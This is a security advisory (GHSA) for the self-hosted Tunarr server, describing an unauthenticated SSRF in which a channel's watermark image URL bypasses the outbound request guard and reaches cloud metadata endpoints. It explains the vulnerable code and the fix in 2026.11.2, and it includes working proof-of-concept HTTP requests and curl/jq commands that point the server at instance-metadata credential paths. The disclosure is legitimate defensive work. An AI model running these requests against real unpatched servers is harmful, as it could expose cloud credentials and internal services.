---
title: Unauthenticated SSRF via channel watermark URL bypasses the outbound request guard
summary: Anyone who can reach a Tunarr server can make it fetch almost any address, cloud metadata included, by setting it as a channel's watermark image. There's no login to get past.
ghsa: GHSA-g494-77px-vx6m
repo: chrisbenincasa/tunarr
severity: low
cvss: CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:N
score: 3.7
cwes: [CWE-918]
ecosystem: self-hosted
packages:
  - { name: tunarr, affected: '< 2026.11.2', patched: 2026.11.2 }
fixes:
  - https://github.com/chrisbenincasa/tunarr/pull/2498
credits:
  - { login: sudohorus, role: reporter }
  - { login: Liam-G, role: finder }
  - { login: NotAFlightRisk, role: finder }
  - { login: chrisbenincasa, role: remediation_developer }
  - { login: chrisbenincasa, role: coordinator }
timeline:
  - { date: 2026-09-17, event: reported }
  - { date: 2026-09-28, event: triaged }
  - { date: 2026-10-15, event: reported, note: by us as GHSA-vjhf-3c9j-5p75 }
  - { date: 2026-11-08, event: patched }
  - { date: 2026-11-09, event: released, note: 2026.11.2 }
  - { date: 2026-12-17, event: published }
links:
  - { label: 2026.11.2 release notes, url: 'https://github.com/chrisbenincasa/tunarr/releases/tag/v2026.11.2' }
---

## Summary

Creating or updating a channel takes a watermark image URL and hands it to the image cache, which fetches it server-side. That fetch uses plain axios with no agent, so it skips the `outboundRequestGuard` that every media-source request goes through. The only check on the URL is `!hostname.includes('localhost')`, which doesn't stop `127.0.0.1`, `169.254.169.254`, or any internal hostname. The API has no auth, so anyone who can reach the server can make it request an arbitrary URL.

## Details

Setting a channel watermark URL ends up here, in `server/src/db/channel/BasicChannelRepository.ts` (updateChannel, around line 204):

```ts
if (
  isNonEmptyString(updateReq.watermark?.url) &&
  URL.canParse(updateReq.watermark.url)
) {
  const url = updateReq.watermark?.url;
  const parsed = new URL(url);
  if (!parsed.hostname.includes('localhost')) {
    await Result.attemptAsync(() =>
      this.cacheImageService.getOrDownloadImageUrl(url),
    );
  }
}
```

The one gate is the substring check on line 209. `127.0.0.1` doesn't contain "localhost", and neither does `169.254.169.254` or `metadata.google.internal`, so they all pass. There's no `checkOutboundUrl` call on this path and no agent.

`getOrDownloadImageUrl` registers the URL and downloads it in `server/src/services/cacheImageService.ts`. The fetch on line 108 is plain axios:

```ts
const response = await axios.request<stream.Readable>(requestConfiguration);
```

Compare that with `server/src/util/outboundRequests.ts`, where you built a four-layer guard (checkOutboundUrl, guardedLookup, guardAgentConnections, beforeRedirect) to keep requests off `169.254.169.254` and friends, and wired it into BaseApiClient / Jellyfin / Emby. This path uses none of it. `axios.request` with no `httpAgent`/`httpsAgent` gets the default agents, so guardedLookup and guardAgentConnections never run.

That the API is unauthenticated is stated in your own comments - `outboundRequests.ts:356` ("The API is unauthenticated, so anything we hand back ... is available to an attacker") and `Server.ts:59`. So the watermark URL is attacker-controlled with no login. The same fetch path is also reached from `server/src/stream/ProgramStream.ts:351` (watermarkUrl).

Worth noting: `ArtworkService` already has a test (`ArtworkService.test.ts:111`) guarding against an unauthenticated caller, referencing GHSA-h3r4-r2f2-qf59 against ErsatzTV. So this exact class was on your radar for the artwork path - the channel watermark path into cacheImageService just isn't covered by the guard.

## Proof of concept

Tested against master, commit `2b68d4ea5d5919464dea4e1407d880f0313d00cd` (v1.2.0-dev.1), with the server actually running.

Setup: a local HTTP server on `127.0.0.1:9899` standing in for a cloud metadata endpoint, returning fake AWS credentials. Tunarr started normally with its default SQLite database.

**Step 1: send the payload (no auth header)**

```http
PUT /api/channels/d697c8b7-afb1-4c49-933b-237a0808cb30 HTTP/1.1
Host: 127.0.0.1:8000
Content-Type: application/json

{
  "id": "d697c8b7-...",
  "name": "test",
  ...
  "watermark": {
    "url": "http://127.0.0.1:9899/latest/meta-data/iam/security-credentials/admin",
    "enabled": true,
    "position": "bottom-right",
    "width": 10,
    "verticalMargin": 5,
    "horizontalMargin": 5,
    "duration": 0,
    "opacity": 100
  }
}
```

Response: `HTTP 200` - the URL was accepted and the server immediately fetched it.

**Step 2: victim server received the inbound request from tunarr**

```
[victim] Inbound request: GET /latest/meta-data/iam/security-credentials/admin from 127.0.0.1
```

**Step 3: response cached on disk under predictable path**

The cache key is `md5(url).base64url` (`cacheImageService.ts` ~line 159):

```ts
const encodedUrl = crypto.createHash('md5').update(imageUrl).digest('base64url');
```

Pre-computing the hash:
```
md5("http://127.0.0.1:9899/latest/meta-data/iam/security-credentials/admin").base64url
= JMowz2S6AHGt2YUVzaS0Pw
```

The file was written to `<db-dir>/cache/images/JMowz2S6AHGt2YUVzaS0Pw` and contained exactly what the victim server returned:

```
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
AWS_SESSION_TOKEN=AQoDYXdzEJr//////////FAKETOKEN==
expiration: 2099-01-01T00:00:00Z
```

The database entry confirms the URL-to-hash mapping:

```sql
SELECT hash, url, mime_type FROM cached_image;
-- JMowz2S6AHGt2YUVzaS0Pw | http://127.0.0.1:9899/.../admin | text/plain
```

As a sanity check: `http://localhost:9899` is blocked by the substring check while `http://127.0.0.1:9899` - the same host - goes through.

Note on HTTP readback: the route `GET /cache/images/:hash` exists in the source and would let the attacker retrieve the cached response, but it currently errors because `cacheImageService` is missing the `@inject` decorator on `ServerContext`. That's a separate bug, and it doesn't change the core finding - the server does make the outbound request and the response lands on disk.

## Impact

Unauthenticated server-side request forgery (CWE-918). Anyone who can reach a Tunarr instance can make it issue GET requests to any http/https address the substring check doesn't catch - internal services on the host's network and cloud instance metadata - without logging in. The response content is stored in the server's cache directory. On a cloud deployment, the target is `http://169.254.169.254/` or equivalents. It's GET-only; the filter does stop a literal `localhost`, just not `127.0.0.1` or any internal IP or hostname.

The fix is to send this fetch through the guard you already have: apply `outboundRequestGuard` to the cacheImageService axios instance (and/or call `checkOutboundUrl` before download), the way BaseApiClient does, and drop the `includes('localhost')` check. Happy to test a patch.

## Our report

Tunarr's HTTP API has no authentication in the default configuration. When a channel is updated with a watermark image URL, the server fetches that URL itself without the SSRF guard the rest of the app applies, so an unauthenticated client can make it reach the cloud instance-metadata endpoints that guard exists to block.

`BasicChannelRepository.updateChannel` takes `watermark.url` from the request body and, unless the host contains the string `localhost`, hands it to `CacheImageService.getOrDownloadImageUrl`, which fetches it with a bare `axios.request`. That uses axios's default agent, so it misses `outboundRequestGuard` and `checkOutboundUrl` (server/src/util/outboundRequests.ts), which the media-source scan and status paths use to refuse cloud-metadata destinations (`169.254.0.0/16`, `metadata.google.internal`, IPv6 link-local). Private and loopback addresses are allowed there on purpose, so the gap that matters is the metadata block. The `PUT /api/channels/:id` route is `authRequired: false`, like the rest of the API.

On a cloud-hosted instance an unauthenticated client can drive server-side GETs to the instance-metadata service and the other hosts the guard refuses. The response is not returned to the client in this build (the `/cache/images` read-back path errors), so it is a blind request, but it defeats the control Tunarr added for exactly these destinations.

## Our proof of concept

Verified against the published image `chrisbenincasa/tunarr:latest` (v2026.10.2) with no auth configured. The media-source status endpoint refuses a metadata host:

```
BASE=http://TUNARR_HOST:8000
curl -s -X POST $BASE/api/media-sources/foreignstatus -H 'content-type: application/json' -d '{"type":"plex","accessToken":"x","uri":"http://metadata.google.internal:8000"}'
# -> {"healthy":false,"status":"unreachable"}   (checkOutboundUrl blocks it)
```

The watermark path does not. As an unauthenticated client, create a channel and update it with the watermark pointed at the same host:

```
TC=$(curl -s $BASE/api/transcode_configs | jq -r '.[0].id')
CH='{"name":"x","number":9001,"duration":60000,"groupTitle":"x","guideMinimumDuration":30000,"icon":{"path":"","width":0,"duration":0,"position":"bottom-right"},"id":"00000000-0000-0000-0000-000000000000","startTime":0,"stealth":false,"offline":{"mode":"pic"},"streamMode":"hls","transcodeConfigId":"'"$TC"'","disableFillerOverlay":false,"subtitlesEnabled":false}'
CID=$(curl -s -X POST $BASE/api/channels -H 'content-type: application/json' -d '{"type":"new","channel":'"$CH"'}' | jq -r .id)
PUTBODY=$(echo "$CH" | jq --arg id "$CID" '.id=$id | .watermark={url:"http://metadata.google.internal/computeMetadata/v1/",enabled:true,width:10,verticalMargin:0,horizontalMargin:0}')
curl -s -X PUT $BASE/api/channels/$CID -H 'content-type: application/json' -d "$PUTBODY"
```

The server issues the GET to `metadata.google.internal`. On my test box I aliased that host to the instance so I could read the fetched body back out of the image cache as proof; on a cloud deployment the same request reaches the live metadata service at `169.254.169.254` / `metadata.google.internal`.

## Patches

Fixed in 2026.11.2. Images for the cache now go through the same outbound guard as the media sources, an image can't be bigger than 10 MB, and a download that fails part-way gets deleted.
